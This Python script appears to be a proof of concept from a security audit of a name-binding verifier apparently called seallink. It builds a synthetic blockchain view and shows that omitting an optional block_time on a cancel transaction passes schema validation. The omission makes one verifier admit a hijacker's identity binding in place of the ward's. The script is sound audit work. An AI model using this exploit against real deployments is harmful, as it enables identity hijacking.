#!/usr/bin/env python3
"""PoC for F-04 (H3-03, Class I BLOCKER):
Missing optional block_time on ward 0x10 cancel passes conformance/schemas/chainview.schema.json
with 0 errors and causes two-identity split-brain (ADMIT id/ward vs ADMIT id/hijack).

Root cause:
  tools/seallink_verifier.py:6567-6589 & SPEC-04:217 treat cancel_bt is None as
  locked_by_maj = True ("failing closed as locked out if omitted"), silently
  discarding a valid pre-majority ward 0x10 cancellation whenever optional
  block_time is omitted from ChainView.
  - Verifier A (negative control, block_time < T present at 749050) -> ADMIT id/ward.
  - Verifier B (omits optional block_time at 749050; 0 schema errors) -> ADMIT id/hijack.
"""
import copy
import json
import sys
from pathlib import Path

REPO_ROOT = Path(__file__).resolve().parents[3]
sys.path.insert(0, str(REPO_ROOT / "tools"))

import jsonschema
from referencing import Registry, Resource

import seallink_ref as sl
import seallink_verifier as sv

assert sv.jsonschema_available(), "Draft 2020-12 jsonschema required"

GENESIS = "000000000062b72c5e2ceb45fbc8587e807c155b0da735e6483dfba2f0a9c770"
DER = sv.make_segwit_input("0" * 64, 0, sighash=0x01)["witness"][0]


def _h32(s: str) -> str:
    return sl.sha256(f"f04:{s}".encode()).hex()


def _bh(h: int) -> str:
    return _h32(f"blk-{h}")


def _kp(s: str) -> dict:
    sk = sl.deterministic_privkey(f"f04:{s}")
    pk33 = sl.compressed_pubkey(sk)
    return {
        "sk": sk,
        "pk33": pk33,
        "xonly": sl.xonly_pubkey(sk),
        "spk": sl.compile_script_policy({"kind": "key", "pk": pk33})[0].hex(),
        "pol": {"kind": "key", "pk": pk33},
    }


def _mk_chain(tip_h: int = 750500, now: int = 1770000000, span: int = 3000) -> dict:
    blks = {_bh(h): h for h in range(tip_h - span, tip_h + 1)}
    bts = {str(h): now - (tip_h - h) * 600 for h in range(tip_h - span, tip_h + 1)}
    fk = _kp("funder")
    ftx = _h32("fund")
    return {
        "network": "main",
        "genesis": GENESIS,
        "tip_height": tip_h,
        "tip_hash": _bh(tip_h),
        "tip_header_time": now - 60,
        "tip_first_sight": now - 30,
        "now": now,
        "clock_watermark": now - 100,
        "tip_median_time_past": now - 300,
        "credible_utc_interval": [now - 10, now + 10],
        "best_header_height": tip_h,
        "in_ibd": False,
        "txindex": True,
        "node_reachable": True,
        "observation_bracket": {
            "consistent": True,
            "start": {"height": tip_h, "hash": _bh(tip_h)},
            "end": {"height": tip_h, "hash": _bh(tip_h)},
        },
        "comparison_peers": [
            {"id": "p1", "height": tip_h, "hash_at_tip": _bh(tip_h), "healthy": True},
            {"id": "p2", "height": tip_h, "hash_at_tip": _bh(tip_h), "healthy": True},
        ],
        "blocks": blks,
        "block_times": bts,
        "names": {},
        "txs": {
            ftx: {
                "block_hash": _bh(tip_h - span + 10),
                "block_time": bts[str(tip_h - span + 10)],
                "confirmed_height": tip_h - span + 10,
                "outputs": {"0": {"script_pubkey_hex": fk["spk"], "value_sat": 1000000}},
            }
        },
        "_ftx": ftx,
        "_fk": fk,
    }


def _wi(ch: dict, ptx=None, pv: int = 0, ki=None, sh: int = 0x01) -> dict:
    ptx = ptx or ch["_ftx"]
    ki = ki or ch["_fk"]
    return sv.make_segwit_input(
        ptx, pv, sighash=sh, witness_extra=[ki["pk33"]], prevout_script_pubkey_hex=ki["spk"]
    )


def _add_tx(ch: dict, txid: str, h: int, outs: dict, inputs=None, opret=None) -> None:
    o = copy.deepcopy(outs)
    if opret is not None and "0" not in o:
        o["0"] = {"script_pubkey_hex": opret, "value_sat": 0}
    ch["txs"][txid] = {
        "block_hash": _bh(h),
        "block_time": ch["block_times"][str(h)],
        "confirmed_height": h,
        "inputs": inputs if inputs is not None else [_wi(ch)],
        "outputs": o,
    }


def _add_name(ch: dict, name: str, reg: dict, pol: dict, val: dict, fh: int = 748000, uh: int = 748100, extras=None) -> dict:
    rec = sv.make_name_history(
        name, reg, pol, val, first_height=fh, update_height=uh, extra_updates=extras, firstupdate_self_funded=True
    )
    for u in rec["updates"]:
        u["block_hash"] = _bh(u["confirmed_height"])
        u["block_time"] = ch["block_times"][str(u["confirmed_height"])]
    ch["names"][name] = rec
    return rec


def _chainview_validator() -> jsonschema.Draft202012Validator:
    resources = []
    for p in list((REPO_ROOT / "schemas").glob("*.json")) + list((REPO_ROOT / "conformance" / "schemas").glob("*.json")):
        doc = json.loads(p.read_text(encoding="utf-8"))
        if "$id" in doc:
            resources.append((doc["$id"], Resource.from_contents(doc)))
    registry = Registry().with_resources(resources)
    cv_schema = json.loads((REPO_ROOT / "conformance" / "schemas" / "chainview.schema.json").read_text(encoding="utf-8"))
    return jsonschema.Draft202012Validator(cv_schema, registry=registry)


def main() -> None:
    now = 1770000000
    t_maj = now + 1000000  # Ward is strictly pre-majority
    salt_m = _h32("salt-maj")
    ch = _mk_chain(tip_h=750500, now=now)

    ki_o, ki_c = _kp("iss-o"), _kp("iss-c")
    kw, kb2 = _kp("ward"), _kp("b2-hijack")
    kbs, kss, kd, ka, kc = _kp("bs"), _kp("ss"), _kp("disp"), _kp("arb"), _kp("chal")
    both_pol = {"kind": "branch", "template": "both_of_2", "keys": sl.canonical_branch_pair(kd["pk33"], ka["pk33"])}
    both_spk, both_ws = sl.compile_script_policy(both_pol)

    iss_reg = {"txid": _h32("iss-fu"), "vout": 0}
    iss_pin = {"name": "id/reg", "registration": iss_reg}
    iss_rpin = {
        "name": "id/reg",
        "owner_policy": ki_o["pol"],
        "registration": iss_reg,
        "role_policy": {"m": 1, "pks": [ki_c["xonly"]]},
    }
    _add_name(ch, "id/reg", iss_reg, ki_o["pol"], {"link": {"cred": ki_c["xonly"]}}, fh=748000, uh=748100)

    bs_tx, ss_tx, rs_tx, rcs_tx, vs_tx = _h32("bs"), _h32("ss"), _h32("rs"), _h32("rcs"), _h32("vs")
    for txid_s, spk_s in [
        (bs_tx, kbs["spk"]),
        (ss_tx, kss["spk"]),
        (rs_tx, both_spk.hex()),
        (rcs_tx, both_spk.hex()),
        (vs_tx, both_spk.hex()),
    ]:
        _add_tx(ch, txid_s, 748200, {"0": {"script_pubkey_hex": spk_s, "value_sat": 1000}})

    qmap = {c: {"num": 1, "den": 1, "min": 1} for c in ("routine_read", "effect_grant", "contract_assent", "custody_change")}
    kg1 = _kp("g1")
    g1_reg = {"txid": _h32("g1-fu"), "vout": 0}
    g1_pin = {"name": "id/g1", "owner_policy": kg1["pol"], "registration": g1_reg}

    orig_p = {
        "binding_seal": {"script_policy": kbs["pol"], "txid": bs_tx, "vout": 0},
        "claims": {
            "intended_name": "id/ward",
            "intended_owner_policy": kw["pol"],
            "majority_commitment": sl.clause_commit(salt_m, {"majority_unix": t_maj}),
        },
        "genesis": GENESIS,
        "issuer": iss_rpin,
        "guardian_policy": {
            "appointment_delay_blocks": 10,
            "arbiter_pk": ka["pk33"],
            "challenger_pk": kc["pk33"],
            "disposer_pk": kd["pk33"],
            "quorums": qmap,
            "revision": 1,
            "revision_size": 1,
            "roster_seal": {"script_policy": both_pol, "txid": rs_tx, "vout": 0},
            "slots": [
                {
                    "slot": 1,
                    "initial_guardian_commitment": sl.clause_commit(_h32("gsalt"), g1_pin),
                    "vacant_utxo": {"txid": vs_tx, "vout": 0},
                }
            ],
        },
        "name_recovery": {
            "mode": "dual_party_delayed",
            "disposer_pk": kd["pk33"],
            "arbiter_pk": ka["pk33"],
            "delay_blocks": 144,
            "recovery_seal": {"script_policy": both_pol, "txid": rcs_tx, "vout": 0},
        },
        "network": "main",
        "origin_class": "person",
        "request_sha256": _h32("req"),
        "status_seal": {"script_policy": kss["pol"], "txid": ss_tx, "vout": 0},
        "subject_initial_key": kw["xonly"],
        "type": "seallink-origin/1",
    }
    orig_env = sl.sign_envelope(orig_p, [ki_c["sk"]])
    oid = sl.object_id(orig_p)
    orig_atx = _h32("oatx")
    _add_tx(ch, orig_atx, 748300, {}, opret=sl.encode_opreturn(0x09, sl.content_addr(orig_env)).hex())

    b1_reg = {"txid": _h32("b1-fu"), "vout": 0}
    b1_obj = {
        "binding_mode": "initial",
        "genesis": GENESIS,
        "name": "id/ward",
        "network": "main",
        "origin_id": oid,
        "owner_policy": kw["pol"],
        "registration": b1_reg,
        "seq": 1,
        "type": "seallink-name-binding/1",
    }
    b1_id = sl.object_id(b1_obj)
    bind_tx = _h32("btx")
    ch["txs"][bs_tx]["outputs"]["0"]["spent_by_txid"] = bind_tx
    _add_tx(
        ch,
        bind_tx,
        748500,
        {},
        inputs=[_wi(ch, bs_tx, 0, kbs)],
        opret=sl.encode_opreturn(0x0C, b1_id, reg_txid_hex=b1_reg["txid"], reg_vout=0).hex(),
    )

    b2_reg = {"txid": _h32("b2-fu"), "vout": 0}
    _add_name(ch, "id/hijack", b2_reg, kb2["pol"], {"link": {"origin": oid}}, fh=748800, uh=748900)
    b2_obj = {
        "binding_mode": "recovery",
        "genesis": GENESIS,
        "name": "id/hijack",
        "network": "main",
        "next_recovery_policy": both_pol,
        "next_recovery_vout": 1,
        "origin_id": oid,
        "owner_policy": kb2["pol"],
        "registration": b2_reg,
        "seq": 2,
        "supersedes_binding_id": b1_id,
        "type": "seallink-name-binding/1",
    }
    b2_id = sl.object_id(b2_obj)
    rec_tx = _h32("rtx")
    ch["txs"][rcs_tx]["outputs"]["0"]["spent_by_txid"] = rec_tx
    rec_in = {
        "prev_txid": rcs_tx,
        "prev_vout": 0,
        "script_sig_hex": "",
        "witness": ["", DER, DER, both_ws.hex()],
        "prevout_script_pubkey_hex": both_spk.hex(),
    }
    _add_tx(
        ch,
        rec_tx,
        749000,
        {"1": {"script_pubkey_hex": both_spk.hex(), "value_sat": 1000}},
        inputs=[rec_in],
        opret=sl.encode_opreturn(0x0C, b2_id, reg_txid_hex=b2_reg["txid"], reg_vout=0).hex(),
    )

    t10 = _h32("cancel-0x10")
    _add_name(
        ch,
        "id/ward",
        b1_reg,
        kw["pol"],
        {"link": {"origin": oid}},
        fh=748400,
        uh=748600,
        extras=[
            {
                "txid": t10,
                "confirmed_height": 749050,
                "value": {},
                "opreturn_hex": sl.encode_opreturn(0x10, b2_id).hex(),
            }
        ],
    )

    v = sv.Tier1Verifier(trusted_origin_issuer_pins=[iss_pin])
    ob = {
        "origin": orig_env,
        "origin_anchor_txid": orig_atx,
        "name_binding_txid": bind_tx,
        "name_binding": b1_obj,
        "recovery_bindings": [b2_obj],
        "opened_majority_unix": t_maj,
        "majority_salt_hex": salt_m,
    }

    # NEGATIVE CONTROL — Verifier A includes block_time (< T_maj) at 749050 -> ADMIT id/ward
    cv_a_raw = {k: val for k, val in ch.items() if not k.startswith("_")}
    assert cv_a_raw["block_times"]["749050"] < t_maj
    st_a, err_a = v.verify_origin_and_status(ob, sv.ChainView(cv_a_raw))
    print(f"NEG_CTRL Verifier A (cancel block_time < T): err={err_a}, active={st_a['binding']['name'] if st_a else None}")
    assert err_a is None and st_a["binding"]["name"] == "id/ward"

    # EXPLOIT — Verifier B omits optional block_time at 749050 (0 schema errors) -> ADMIT id/hijack!
    ch_b = copy.deepcopy(ch)
    ch_b["names"]["id/ward"]["updates"][-1].pop("block_time", None)
    ch_b["block_times"].pop("749050", None)
    cv_b_raw = {k: val for k, val in ch_b.items() if not k.startswith("_")}

    cv_val = _chainview_validator()
    schema_errs = list(cv_val.iter_errors(cv_b_raw))
    print(f"Verifier B ChainView schema errors: {len(schema_errs)}")
    assert len(schema_errs) == 0, f"Unexpected ChainView schema errors: {schema_errs}"

    st_b, err_b = v.verify_origin_and_status(ob, sv.ChainView(cv_b_raw))
    print(f"EXPLOIT Verifier B (omits optional block_time@749050): err={err_b}, active={st_b['binding']['name'] if st_b else None}")
    assert err_b is None and st_b["binding"]["name"] == "id/hijack"
    assert st_a["binding"]["name"] != st_b["binding"]["name"]

    print("PASS: poc_04_cancel_blocktime_splitbrain")


if __name__ == "__main__":
    main()
